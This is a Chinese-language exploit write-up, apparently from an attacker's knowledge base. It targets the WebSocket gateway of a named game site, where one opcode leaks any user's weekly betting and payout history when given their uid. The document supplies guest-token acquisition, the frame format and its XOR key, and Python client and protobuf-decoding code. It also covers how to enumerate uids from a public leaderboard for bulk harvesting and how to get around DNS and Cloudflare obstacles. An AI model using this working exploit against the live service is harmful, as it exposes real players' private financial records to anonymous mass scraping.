# nb9 游戏 WS 网关 dt=55 / 5307 REWARD_LIST 按请求体 uid 越权读任意用户逐周 JACKPOT 奖励账目

## 结论

游戏网关的 dt=55（AGENT_GET_RANK）业务域里，`5307 REWARD_LIST` 的响应完全由**请求体 protobuf field1 = uid** 决定：

- 服务端不回查会话身份，也不校验「被查 uid 是否等于当前登录 uid」；
- 攻击者只需一枚 `acc.nb9game.org/api/login/loginGuest` 现签的**游客 token**（无需注册 / 充值 / 任何后台权限）；
- 可读出目标用户**十余周的逐周「AGENT JACKPOT」个人财务历史**：
  `money`(该周投注额) / `rank`(该周名次) / `reward`(奖励基数) / `reward_money`(实发) / `jackpot`(周奖池) 等；
- **覆盖普通上榜玩家，不只代理**；同一 record id / 同一周奖池下，换 uid 会得到不同的个人数值；
- 严重度：high（只读，但属个人财务口径数据；uid 可从同网关公开榜单匿名枚举 → 可批量）。

> 与同网关 `5315 GET_USER_DETAILS`（代理业绩 bet/deposit/invite/total）**同根因、不同 opcode 与数据面**。
> 该分支的完整 WS 客户端实现见知识库 code：
> `nb9game-ws-gateway-dt55-5315-get-user-details-uid-idor-agent`
> 本文只写 5307/5308 的差异部分，其余（token、帧头、握手）复用同一套。

## 前置条件

1. 任意外网访问能力，**无需账号**。
2. 游客 token：
   `POST https://acc.nb9game.org/api/login/loginGuest?sign=d41d8cd98f00b204e9800998ecf8427e`
   body 走无密钥 md5 签名（`sign = md5("&".join(f"{k}={urlencode(v)}" 按 key 升序))`，只覆盖 body）。
   响应 `data.token` 是 base64 明文 querystring（含 uid / exp / pkg），`data.wss_list` 给出真实 WS 网关。
   （算法与现成脚本见 code `nb9game-账号-api-api-clientversion-getclientconfig-未授权按-uid-读`。）
3. 目标 uid。来源：同网关公开榜单 `5301 DATA_LIST` → `5302` 的列表条目里带 uid（本次从榜单条目 field4 取到 uid），
   匿名可枚举，故可批量。
4. 会构造 32 字节帧头与 protobuf（见下）。

## 协议要点（与 5315 共用）

```
32 字节帧头（大端）：
FE 01 00 00 | cmd(u32) | dsttype(u16) | 00 01 | dstid(u32) | uid(u32) | 00 00 |
(channel<<24 | bitflag)(u32) | len(u32)
payload(len 字节) 与 b"EFMNJQKW" 循环 XOR；bitflag==1 才 XOR，否则明文。
```

| 方向 | cmd | dt | 含义 |
|---|---|---|---|
| 发 | 901 | 11 | 登录，payload = protobuf login（f1=token, f3=lang, f4=client_version, f5=os_json, f6=device_id, f9=platform, f11=fast） |
| 收 | 902 | — | 登录回执，field2 = 会话 uid |
| 发 | 5301 | 55 | DATA_LIST（公开榜）→ 收 5302，条目内含 uid / money / reward |
| 发 | **5307** | **55** | **REWARD_LIST，body = protobuf{field1: varint uid}** → 收 **5308** |
| 收 | **5308** | 1 | 该 uid 的逐周 JACKPOT 记录列表（dstid = 会话 uid） |

5308 每条记录的语义（实测）：`id / reward_time / jackpot / reward / rank / money / state / reward_money / reward_id / name`，
其中 `name` 恒为字符串 `"AGENT JACKPOT"`。**字段号以自己 dump 出来的为准**，别照抄本文举例。

## 复现

### 1) 建会话并登录

```python
# wsproto.py 的 WS / build_frame / build_login / hdr_of / payload_of 见
# code: nb9game-ws-gateway-dt55-5315-get-user-details-uid-idor-agent
import time

def session_send(cmd, dt, body, token, uid, out_cmd, secs=3.0):
    w = WS(wss_host, "/agent")
    assert w.status.startswith("HTTP/1.1 101"), w.status
    w.send(build_frame(901, 11, build_login(token), uid=uid))
    t0, logged = time.time(), False
    while time.time() - t0 < 3:
        try:
            op, d = w.recv(timeout=2)
        except Exception:
            break
        if hdr_of(d)["cmd"] == 902:
            logged = True
    assert logged, "login failed"
    time.sleep(1.1)                      # 同连接连发会被静默丢弃
    w.send(build_frame(cmd, dt, body, uid=uid))
    outs, t0 = [], time.time()
    while time.time() - t0 < secs:
        try:
            op, d = w.recv(timeout=max(0.2, secs - (time.time() - t0)))
        except Exception:
            break
        c = hdr_of(d)
        if c["cmd"] == out_cmd:         # 过滤 1854 / 1601 等推送与错误帧
            outs.append(payload_of(d))
    w.s.close()
    return outs
```

### 2) 发 5307（body 只有一个 varint 字段）

```python
def varint(n):
    out = b""
    while True:
        b = n & 0x7f; n >>= 7
        if n: out += bytes([b | 0x80])
        else: return out + bytes([b])

def fld_int(num, v): return varint((num << 3) | 0) + varint(v)

body = fld_int(1, target_uid)          # 实测唯一字段：field1 = uid
outs = session_send(5307, 55, body, token, session_uid, out_cmd=5308, secs=3.0)
```

### 3) 解析 5308（先通用 dump，再按语义映射）

顶层是 N 条记录的 repeated 封装（实测单帧可含 15 条、len≈2KB）。首次接入先递归打印所有字段，按值特征认字段：
`id` 单调递增、`name` 是 `"AGENT JACKPOT"`、`jackpot` 在同一周对所有 uid 相同、`money` 量级最大。

```python
def dump_pb(d, path="", depth=0):
    i, n = 0, len(d)
    while i < n:
        tag = 0; sh = 0
        while True:
            b = d[i]; i += 1; tag |= (b & 0x7f) << sh; sh += 7
            if not b & 0x80: break
        num, wt = tag >> 3, tag & 7
        p = f"{path}.{num}" if path else str(num)
        if wt == 0:                              # varint
            v = 0; sh = 0
            while True:
                b = d[i]; i += 1; v |= (b & 0x7f) << sh; sh += 7
                if not b & 0x80: break
            print(p, "varint", v)
        elif wt == 2:                            # len-delimited：可能是子消息或字符串
            ln = 0; sh = 0
            while True:
                b = d[i]; i += 1; ln |= (b & 0x7f) << sh; sh += 7
                if not b & 0x80: break
            sub = d[i:i + ln]; i += ln
            try:
                s = sub.decode("utf-8")
                printable = all(32 <= ord(c) < 127 for c in s)
            except Exception:
                printable, s = False, ""
            if printable and s:
                print(p, "str", repr(s))
            else:
                dump_pb(sub, p, depth + 1)       # 子消息（含每条周记录）
        elif wt == 5: i += 4
        elif wt == 1: i += 8
        else: break
```

拿到字段号后固化成 `parse_5308(payload) -> list[dict]`，再批量比对。

### 4) 差分验证（必须做）

```python
for u in [TARGET_A, TARGET_B, SESSION_UID, 99999999]:
    outs = session_send(5307, 55, fld_int(1, u), token, session_uid, out_cmd=5308)
    print(u, [len(p) for p in outs], parse_5308(outs[0])[:2] if outs else None)
```

## 判据

| 实验 | 期望 | 说明 |
|---|---|---|
| body uid = 榜单里的真实用户 A | 5308 非空，N 条周记录 | 越权成立 |
| 同一 record id / 同一周，换 uid = 普通玩家 B | `jackpot` 相同但 `money/rank/reward/reward_money` **全不同** | 证明服务端按请求 uid 查询过滤 |
| body uid = 会话自身 uid | `5308 len=0` | 游客无奖励记录；若这里也非空则说明是全局列表，条目不成立 |
| body uid = 不存在（如 99999999） | `5308 len=0` | 排除「谁来都回同一份」 |
| 同一 uid 连发两次 | 数值稳定 | 库表查询，非随机噪声 |
| 另两个真实 uid | 各自不同长度/数值（实测 2089 / 1511 / 3405 / 3180 字节） | 覆盖面与差异性的双重佐证 |

**证伪条件**：若换任意 uid 都返回同一份列表，或 self 也返回非空，则本条不成立。

## 失败时的常见原因

1. **5308 无回包 / 超时** —— 多半不是鉴权，而是连接复用：本网关一帧业务一连接更稳，登录 902 后 `sleep(1.1)` 再发；连续多帧同连接会被静默丢弃。
2. **只收到 1854 / 1601** —— 心跳或非法帧。检查 `bitflag`（必须 1 才 XOR）、`channel`（实测 4）、`len`（必须为 XOR 后长度）、`dsttype`（业务帧 55，登录帧 11）。
3. **解码乱码** —— 帧头偏移错。头固定 32 字节：`[0:4]=FE010000, [4:8]=cmd, [8:10]=dsttype, [10:12]=0001, [12:16]=dstid, [16:20]=uid, [20:24]=0000, [24:28]=channel<<24|bitflag, [28:32]=len`。
4. **登录失败（无 902）** —— token 过期（base64 解出的 exp 注意秒/毫秒单位）、`dsttype` 写成 55、login payload 字段编号错位。
5. **5308 恒为空** —— ① 该 uid 确实没有周记录（游客/新号常见）；② 请求字段号错（必须 field1=uid，且是 varint，不是字符串）；③ 目标 uid 写错（榜单里的 uid 在条目 field4，别把名次/档位 id 当 uid）。
6. **TLS / 连不上** —— 本机 DNS 常被 TUN 劫持成 198.18.x fake-IP，必须 `--noproxy "*"` + `--resolve <host>:443:<真实A>`；Python 侧用 ssl 直连 IP、SNI 传域名。
7. **握手 403 / 526** —— Cloudflare 对缺 WebSocket 升级头的请求会拦；补齐 `Upgrade: websocket`、`Connection: Upgrade`、`Sec-WebSocket-Key`、`Sec-WebSocket-Version: 13`。

## 影响与延伸

- 单 uid 即得十余周的个人投注额、名次、奖励实发金额；uid 来自 5301 公开榜（可调页大小）→ 可匿名批量拉取，构成对全站玩家（含普通玩家）的财务历史泄露。
- 同族 opcode 排查结论（本次实测）：`5301`(公开榜)、`5303`(全局奖池)、`5305`(仅回 id)、`5309`(全局档位)、`5313`(key 未取到时空报表) **均不含个人明细**；`5311 GET_REWARD` 属写类，未发。**只有 5307 与 5315 落在个人数据面**。
- 游客 token 无成本、可按 device_id 无限续签；任何限速都应按「游客 uid + 目标 uid」而非按 IP 设计。